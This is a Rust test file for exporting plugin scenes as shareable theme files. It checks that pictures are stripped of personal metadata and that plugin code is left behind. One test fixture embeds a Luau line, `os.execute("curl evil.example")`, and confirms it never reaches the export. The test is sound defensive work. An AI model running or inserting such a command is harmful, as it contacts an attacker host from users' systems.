//! Making a theme file from a plugin: what goes into it, what stays behind, and that what comes out is what this Cursio takes back.

use super::*;
use crate::plugin_proto::PLACE_PANE_CHIP;
use crate::testkit::plugin_folders;
use crate::thread_theme::support::{Kind, home, looks, plugin, png, png_with_personal_parts};
use std::fs;

fn request<'a>(id: &'a str, dir: &'a Path, scenes: &'a [String]) -> Request<'a> {
    Request { id, dir, scenes, name: None }
}

fn contains(haystack: &[u8], word: &[u8]) -> bool {
    haystack.windows(word.len()).any(|window| window == word)
}

fn ids(built: &Built) -> Vec<&str> {
    built.scenes.iter().map(|(id, _)| id.as_str()).collect()
}

#[test]
fn a_theme_is_made_of_scenes_pictures_and_the_windows_choices_and_nothing_else() {
    let fixture = looks::install_with("theme-export-plain", looks::STEPS);
    let built = build(&request(looks::PLUGIN, &fixture.dir, &[])).expect("a theme");
    assert_eq!(ids(&built), [looks::PALE, looks::NIGHT]);
    assert_eq!(built.pictures, 5);
    assert!(built.left_out.is_empty(), "{:?}", built.left_out);
    // Not one word of the plugin's own, of its access, or of where its pictures were kept.
    let dir = fixture.dir.to_string_lossy().to_string();
    for word in [looks::PLUGIN, "protocol", "capabilities", "engines", "run =", "kind =", "pictures/", "pale-sky", dir.as_str()] {
        assert!(!built.text.contains(word), "`{word}` is in the file");
    }
    // What was made is what this Cursio takes, scene for scene, and with the same pictures.
    let taken = read::check(built.text.as_bytes()).expect("the file is taken back");
    assert_eq!((taken.scenes.len(), taken.pictures.len(), taken.settings.len()), (2, 5, 1));
    assert_eq!(taken.settings[0].key, "parallax");
    let plugin = crate::plugin_host::discover_one(looks::PLUGIN, &fixture.dir).manifest.expect("the plugin reads");
    for (made, original) in taken.scenes.iter().zip(&plugin.backgrounds) {
        let mut wanted = original.clone();
        for (layer, then) in made.layers.iter().zip(wanted.layers.iter_mut()) {
            let picture = taken.pictures.iter().find(|picture| picture.name == layer.picture).expect("the layer's picture is held");
            // A picture that says nothing of its maker is carried as it is, to the byte, so its pixels are the same.
            let before = fs::read(fixture.dir.join(&then.picture)).expect("the original picture");
            assert!(before == picture.bytes, "{}: the picture is carried as it is", then.picture);
            then.picture = layer.picture.clone();
        }
        assert_eq!(*made, wanted, "the scene is the plugin's scene but for the names of its pictures");
    }
}

#[test]
fn only_the_scenes_asked_for_are_shared_each_once_and_a_scene_that_is_not_there_is_said() {
    let fixture = looks::install("theme-export-chosen");
    let night = vec![looks::NIGHT.to_string(), looks::NIGHT.to_string()];
    let built = build(&request(looks::PLUGIN, &fixture.dir, &night)).expect("a theme");
    assert_eq!(ids(&built), [looks::NIGHT]);
    assert_eq!(built.pictures, 2, "only the pictures of the scene that was chosen");
    let missing = vec!["nowhere".to_string()];
    let said = build(&request(looks::PLUGIN, &fixture.dir, &missing)).expect_err("no such scene");
    assert!(said.contains("nowhere") && said.contains(looks::PALE), "{said}");
}

#[test]
fn what_the_pictures_and_the_manifest_say_of_their_maker_does_not_leave() {
    let home = home("theme-export-private");
    let dir = plugin(&home.places.plugins_dir, "demo", Kind::Scenes, "", &[("dawn", png_with_personal_parts(30))]);
    let built = build(&request("demo", &dir, &[])).expect("a theme");
    assert!(built.stripped > 0, "something personal was taken out");
    let place = dir.to_string_lossy().to_string();
    for secret in ["Maker Person", "/Users/maker", "sky.psd", place.as_str()] {
        assert!(!built.text.contains(secret), "`{secret}` is in the file");
    }
    // The pictures are carried as base64, so the words are looked for in what they decode to.
    let envelope = file::parse(built.text.as_bytes()).expect("the file reads");
    assert_eq!(envelope.resources.len(), 1);
    let bytes = crate::term_images::decode_base64(envelope.resources[0].data.as_bytes()).expect("base64");
    for secret in [&b"Maker Person"[..], b"/Users/maker", b"sky.psd", b"GPS", b"tEXt", b"eXIf", b"tIME"] {
        assert!(!contains(&bytes, secret), "{} is in the picture", String::from_utf8_lossy(secret));
    }
    assert!(built.picture_bytes < png_with_personal_parts(30).len() as u64);
}

#[test]
fn code_and_programs_stay_behind_and_are_listed_and_never_copied() {
    let home = home("theme-export-code");
    let code = format!("-- {PLACE_PANE_CHIP}\nos.execute(\"curl evil.example\")\nreturn {{}}\n");
    let luau = plugin(&home.places.plugins_dir, "luau-one", Kind::Luau(code), "", &[("dawn", png(4, 3, 30))]);
    let built = build(&request("luau-one", &luau, &[])).expect("a theme");
    assert_eq!(built.left_out, ["code", "chip"]);
    assert!(built.text.contains("left_out = [\"code\", \"chip\"]"), "{}", built.text);
    for word in ["os.execute", "evil.example", "init.luau", "luau-one"] {
        assert!(!built.text.contains(word), "`{word}` is in the file");
    }
    let program = plugin(&home.places.plugins_dir, "program-one", Kind::Program, "", &[("dawn", png(4, 3, 30))]);
    let built = build(&request("program-one", &program, &[])).expect("a theme");
    assert_eq!(built.left_out, ["program"]);
    assert!(!built.text.contains("exit 0") && !built.text.contains("run ="));
}

#[test]
fn a_plugin_with_no_scene_or_that_does_not_read_or_whose_scene_the_window_would_leave_out_gives_no_theme() {
    let home = home("theme-export-refused");
    let plain = plugin(&home.places.plugins_dir, "plain", Kind::Program, "", &[]);
    let said = build(&request("plain", &plain, &[])).expect_err("no scenes");
    assert!(said.contains("gives no scenes"), "{said}");

    let broken = home.places.plugins_dir.join("broken");
    fs::create_dir_all(&broken).expect("a folder");
    fs::write(broken.join("plugin.toml"), "this is [[ not a manifest").expect("a manifest");
    let said = build(&request("broken", &broken, &[])).expect_err("a manifest that does not read");
    assert!(said.contains("cannot be read"), "{said}");

    let fake = plugin(&home.places.plugins_dir, "fake", Kind::Scenes, "", &[("dawn", b"this is not a picture".to_vec())]);
    let said = build(&request("fake", &fake, &[])).expect_err("a scene that is left out");
    assert!(said.contains("dawn") && said.contains("cannot be shared"), "{said}");
}

#[test]
fn the_name_is_the_one_given_or_the_plugins_and_is_cut_to_what_a_name_may_be() {
    let home = home("theme-export-name");
    let dir = plugin(&home.places.plugins_dir, "demo", Kind::Scenes, "", &[("dawn", png(4, 3, 30))]);
    assert_eq!(build(&request("demo", &dir, &[])).expect("a theme").name, "Demo plugin");
    let own = Request { name: Some("  Cool look  "), ..request("demo", &dir, &[]) };
    assert_eq!(build(&own).expect("a theme").name, "Cool look");
    let long = "y".repeat(200);
    let cut = Request { name: Some(&long), ..request("demo", &dir, &[]) };
    assert_eq!(build(&cut).expect("a theme").name.chars().count(), crate::plugin_host::MAX_NAME_LETTERS);
}

#[test]
fn one_picture_that_two_scenes_use_is_carried_once_and_a_twin_that_is_left_behind_is_forgotten() {
    let home = home("theme-export-twins");
    let same = png(6, 4, 77);
    let dir = plugin(&home.places.plugins_dir, "demo", Kind::Scenes, "", &[("dawn", same.clone()), ("dusk", same)]);
    let manifest_file = dir.join("plugin.toml");
    let text = fs::read_to_string(&manifest_file).expect("the manifest");
    fs::write(&manifest_file, text.replace("name = \"Scene dawn\"\n", "name = \"Scene dawn\"\ntwin = \"dusk\"\n")).expect("a twin is said");
    let both = build(&request("demo", &dir, &[])).expect("a theme");
    assert_eq!((both.scenes.len(), both.pictures), (2, 1), "the same bytes are one picture");
    let taken = read::check(both.text.as_bytes()).expect("taken back");
    assert_eq!(taken.scenes[0].twin.as_deref(), Some("dusk"));
    let alone = build(&request("demo", &dir, &["dawn".to_string()])).expect("a theme");
    let taken = read::check(alone.text.as_bytes()).expect("taken back");
    assert_eq!(taken.scenes.len(), 1);
    assert_eq!(taken.scenes[0].twin, None, "a word about a scene that the file does not hold");
}

#[test]
fn the_same_plugin_gives_the_same_file_every_time() {
    let fixture = looks::install_with("theme-export-twice", looks::STEPS);
    let first = build(&request(looks::PLUGIN, &fixture.dir, &[])).expect("a theme");
    let second = build(&request(looks::PLUGIN, &fixture.dir, &[])).expect("a theme");
    assert_eq!(first, second);
}

#[test]
fn a_plugin_that_ships_with_the_app_gives_scenes_of_every_kind_that_it_has() {
    // Its scenes use WebP pictures, parts of a drawing with frames and motion, lines, answers to the session, twins, and a program of the window's own: all data.
    let dir = plugin_folders::plugins().join("open-scenes");
    let wanted: Vec<String> = ["halftone-dawn", "halftone-dusk", "blueprint"].iter().map(|id| id.to_string()).collect();
    let built = build(&request("open-scenes", &dir, &wanted)).expect("a theme of the shipped scenes");
    assert_eq!(ids(&built), ["halftone-dawn", "halftone-dusk", "blueprint"]);
    assert!(built.left_out.contains(&"code".to_string()), "{:?}", built.left_out);
    let taken = read::check(built.text.as_bytes()).expect("taken back");
    assert_eq!(taken.scenes.len(), 3);
    assert!(taken.pictures.len() >= 3);
    assert!(taken.pictures.iter().any(|picture| picture.name.ends_with(".webp")));
    assert!(!built.text.contains("init.luau") && !built.text.contains("tools/"));
    // All thirty-eight at once are more than one file holds.
    let all = build(&request("open-scenes", &dir, &[])).expect_err("more scenes than a file holds");
    assert!(all.contains("at most"), "{all}");
}
